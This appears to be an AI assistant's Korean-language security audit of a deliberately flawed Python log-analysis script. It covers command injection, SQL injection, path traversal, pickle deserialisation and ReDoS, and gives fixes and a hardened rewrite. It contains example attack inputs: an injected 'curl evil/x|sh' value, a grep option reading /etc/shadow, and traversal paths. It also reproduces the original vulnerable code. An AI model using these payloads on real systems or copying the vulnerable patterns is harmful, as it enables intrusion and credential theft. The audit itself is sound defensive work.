# 스킬 적용 (skills/security-audit/SKILL.md)

과제: 아래 Python 스크립트(로그 분석 탐지 도구)를 보안 감사하라.\n\n```python\nimport os, re, subprocess, sqlite3, sys, pickle\nLOG_DIR = '/var/log/app'\ndef load_log(name):\n    path = os.path.join(LOG_DIR, name)\n    return open(path).read().splitlines()\ndef find_ip_events(ip):\n    out = subprocess.check_output(f'grep {ip} {LOG_DIR}/auth.log', shell=True)\n    return out.decode().splitlines()\ndef match_rule(rule_regex, lines):\n    return [l for l in lines if re.search(rule_regex, l)]\ndef save_hit(db, ip, line):\n    conn = sqlite3.connect(db)\n    conn.execute(\"INSERT INTO hits VALUES ('%s','%s')\" % (ip, line))\n    conn.commit()\ndef load_state(p):\n    return pickle.load(open(p,'rb'))\nif __name__ == '__main__':\n    name, ip, rule = sys.argv[1], sys.argv[2], sys.argv[3]\n    lines = load_log(name)\n    for l in match_rule(rule, lines):\n        save_hit('hits.db', ip, l)\n    print(find_ip_events(ip))\n```\n\n각 결함을 찾아 공격 경로, 영향, 수정 방법을 제시하고, 심각도 순으로 정리하라.

# 보안 감사 결과: 로그 분석 탐지 도구

정적 검토만 했고 코드는 실행하지 않았다. 호출 경로와 배포 환경은 알 수 없다. 그래서 `sys.argv`가 운영자 본인 입력인지, 자동화(SOAR, 웹 래퍼, 티켓 연동)에서 넘어오는 값인지에 따라 일부 심각도가 달라진다. 아래 심각도는 후자를 가정한 값이다. 단, 2번(SQL 인젝션)은 로그 내용이 공격자 영향권에 있다는 로그 분석 도구의 기본 전제만으로 성립한다.

## 요약

| # | 결함 | 심각도 |
|---|------|--------|
| 1 | `find_ip_events`의 OS 명령 인젝션 | 높음~치명 |
| 2 | `save_hit`의 SQL 인젝션 (로그 라인 기원) | 높음 |
| 3 | `load_log`의 경로 순회 / 절대경로 대체 | 높음~중간 |
| 4 | `load_state`의 안전하지 않은 pickle 역직렬화 | 높음 (잠재, 이 스크립트에서는 호출되지 않음) |
| 5 | 사용자 지정 정규식에 의한 ReDoS | 중간 |
| 6 | 탐지 로직 무결성 결함 (grep 정규식 해석, 예외로 인한 탐지 중단, IP 귀속) | 중간~낮음 |
| 7 | 자원 및 파일 처리 (전체 로드, 상대경로 DB, 미종료 핸들) | 낮음 |

---

## 1. OS 명령 인젝션 (높음~치명)

**위치:** `find_ip_events`
```python
subprocess.check_output(f'grep {ip} {LOG_DIR}/auth.log', shell=True)
```
**공격 경로:** `ip`는 `sys.argv[2]`이고 셸에 그대로 보간된다.
- `ip = "1.2.3.4; curl evil/x|sh #"` 또는 `$(...)`를 넣으면 임의 명령이 실행된다.
- 자동화가 로그에서 추출한 IP나 외부 알림 필드를 넘기는 구조라면 원격 공격자가 값을 통제할 수 있다.
- `-f /etc/shadow` 같은 값으로 grep 옵션을 주입할 수도 있다.

**영향:** 이 프로세스 권한(로그를 읽을 수 있는 권한이므로 보통 높음)으로 임의 코드가 실행된다. 보안 도구 자체가 침투 경로가 된다.

**수정:** 셸을 쓰지 않고, IP를 엄격히 검증하며, 그냥 Python으로 처리하는 편이 낫다.
```python
import ipaddress
ip = str(ipaddress.ip_address(ip))   # 형식이 아니면 ValueError
```
grep을 꼭 써야 한다면 `subprocess.run(['grep','-F','-e',ip,'--',path], check=False)`처럼 리스트 인자와 `-F`, `--`를 쓴다.

## 2. SQL 인젝션 (높음)

**위치:** `save_hit`
```python
"INSERT INTO hits VALUES ('%s','%s')" % (ip, line)
```
**공격 경로:** `line`은 로그 한 줄이다. 로그 안의 사용자명, User-Agent, 요청 경로 등은 공격자가 마음대로 심을 수 있다(로그 포이즈닝). 예: `x' || (SELECT ...) || '`
- sqlite3의 `execute`는 다중 구문을 거부하므로 스택 쿼리는 불가능하다. 하지만 서브쿼리로 같은 DB의 다른 테이블 내용을 `hits`에 끌어넣거나, 값을 위조할 수 있다.
- 따옴표 하나만 있어도 `OperationalError`가 나고 메인 루프가 중단된다. 공격자가 의도적으로 따옴표가 든 줄을 남기면 그 뒤의 탐지 결과가 저장되지 않는다. 이는 **탐지 회피**다(6번 참고).

**영향:** 탐지 데이터 위조, 같은 DB 내 데이터 유출, 탐지 파이프라인 중단.

**수정:**
```python
conn.execute("INSERT INTO hits VALUES (?, ?)", (ip, line))
```
연결은 반복마다 새로 열지 말고 한 번 열어 `with`로 트랜잭션과 종료를 관리한다.

## 3. 경로 순회 (높음~중간)

**위치:** `load_log`
```python
path = os.path.join(LOG_DIR, name)
```
**공격 경로:** `name`이 `/etc/shadow`처럼 절대경로이면 `os.path.join`이 `LOG_DIR`을 버리고 그 경로를 쓴다. `../../etc/passwd`도 마찬가지다. 규칙 정규식과 조합하면 임의 파일의 원하는 줄만 골라 `hits.db`에 저장할 수 있다.

**영향:** 프로세스가 읽을 수 있는 임의 파일의 내용이 노출된다. `hits.db`가 다른 사용자에게 읽히면 간접 유출이 된다.

**수정:**
```python
base = os.path.realpath(LOG_DIR)
path = os.path.realpath(os.path.join(base, name))
if os.path.commonpath([base, path]) != base:
    raise ValueError('invalid log name')
```
가능하면 허용 목록(`auth.log`, `app.log` 등)과 함께 쓴다.

## 4. 안전하지 않은 pickle 역직렬화 (높음, 잠재)

**위치:** `load_state(p)` → `pickle.load(open(p,'rb'))`

**현황:** 이 스크립트 안에서는 호출되지 않는다. 하지만 모듈로 import되면 바로 위험해지는 함수다.

**공격 경로:** `p`가 가리키는 파일을 공격자가 쓸 수 있거나(공유 디렉터리, 캐시, 업로드 경로) 경로를 지정할 수 있으면, `__reduce__`를 이용한 악성 pickle로 임의 코드가 실행된다.

**수정:** 상태 저장 형식을 JSON 등으로 바꾼다. 불가피하면 HMAC 서명 검증 후에만 로드하고, 파일 권한을 소유자 전용으로 제한한다. 사용하지 않으면 삭제한다.

## 5. ReDoS (중간)

**위치:** `re.search(rule_regex, l)`

**공격 경로:** 두 가지가 있다.
- `rule`을 외부에서 받는 경우, `(a+)+$` 같은 패턴으로 CPU를 고갈시킬 수 있다.
- 규칙이 고정이어도 중첩 수량자가 있으면, 공격자가 로그 줄(1.의 로그 포이즈닝 경로)을 길게 만들어 스캔을 멈추게 할 수 있다.

**영향:** 탐지 서비스 중단. 이는 곧 탐지 무력화다.

**수정:** `google-re2` 바인딩이나 타임아웃을 지원하는 `regex` 모듈을 쓴다. 사용자 규칙은 길이와 문법을 제한하고, 줄 길이에 상한을 둔다. 규칙은 로딩 시 한 번만 `re.compile`한다.

## 6. 탐지 로직 무결성 결함 (중간~낮음)

- **grep 정규식 해석:** `grep 1.2.3.4`의 `.`는 임의 문자와 매칭된다. `1.2.3.4`는 `1.2.3.45`, `102030400`과도 매칭되어 다른 IP의 이벤트가 섞이거나 잘못 귀속된다. 고정 문자열 `-F`에 경계 검사가 필요하다.
- **종료 코드 처리:** 일치 항목이 없으면 grep이 종료 코드 1을 반환하고 `check_output`이 `CalledProcessError`를 던져 스크립트가 비정상 종료한다.
- **IP 귀속:** `save_hit`에 저장하는 `ip`는 줄에서 추출한 값이 아니라 인자다. 규칙에 걸린 모든 줄이 해당 IP의 이력으로 기록되므로 증적의 신뢰도가 낮다.
- **오류 전파:** 2번의 따옴표 한 글자로 루프가 끊기는 문제와 맞물려, 예외 처리가 없는 부분 실패가 침묵 손실로 이어진다.

## 7. 자원 및 파일 처리 (낮음)

- `open(path).read()`와 `open(p,'rb')`가 닫히지 않는다(`with` 사용).
- 대용량 로그를 전부 메모리에 올린다. 스트리밍 처리가 필요하다.
- DB 파일이 상대경로(`'hits.db'`)라 실행 위치(cwd)에 따라 생성된다. 쓰기 가능한 디렉터리에서 실행하면 공격자가 미리 만든 파일이나 심볼릭 링크를 따라갈 수 있다. 절대경로와 `0600` 권한(`os.umask(0o077)`)을 쓴다.
- 인코딩 지정이 없어 비 UTF-8 바이트가 있으면 예외가 난다(`errors='replace'`).

---

## 수정 예시 (핵심 부분)

```python
import ipaddress, os, re, sqlite3, sys
from contextlib import closing

LOG_DIR = os.path.realpath('/var/log/app')
DB = '/var/lib/loganalyzer/hits.db'

def load_log(name):
    path = os.path.realpath(os.path.join(LOG_DIR, name))
    if os.path.commonpath([LOG_DIR, path]) != LOG_DIR:
        raise ValueError('invalid log name')
    with open(path, encoding='utf-8', errors='replace') as f:
        return f.read().splitlines()

def find_ip_events(ip):
    ip = str(ipaddress.ip_address(ip))
    pat = re.compile(rf'(?<![\d.]){re.escape(ip)}(?![\d.])')
    return [l for l in load_log('auth.log') if pat.search(l)]

def match_rule(rule_regex, lines):
    if len(rule_regex) > 200:
        raise ValueError('rule too long')
    rx = re.compile(rule_regex)          # 가능하면 re2 / 타임아웃 적용
    return [l for l in lines if len(l) < 8192 and rx.search(l)]

def save_hits(db, ip, lines):
    with closing(sqlite3.connect(db)) as conn, conn:
        conn.executemany("INSERT INTO hits VALUES (?, ?)", [(ip, l) for l in lines])

if __name__ == '__main__':
    name, ip, rule = sys.argv[1:4]
    ip = str(ipaddress.ip_address(ip))
    save_hits(DB, ip, match_rule(rule, load_log(name)))
    print(find_ip_events(ip))
```
`load_state`는 삭제하거나 JSON과 서명 검증 방식으로 교체한다.

## 우선순위 권고

1. 명령 인젝션과 SQL 인젝션을 먼저 고친다. 둘 다 몇 줄이면 되고 영향이 가장 크다.
2. 경로 순회를 막고 `pickle`을 제거한다.
3. ReDoS 완화와 탐지 로직 보정을 한다.

호출하는 쪽 코드(누가 `argv`를 채우는지)와 `hits.db`를 읽는 후속 도구를 알려주면 1번과 3번의 실제 도달 가능성과 심각도를 더 정확히 판정할 수 있다.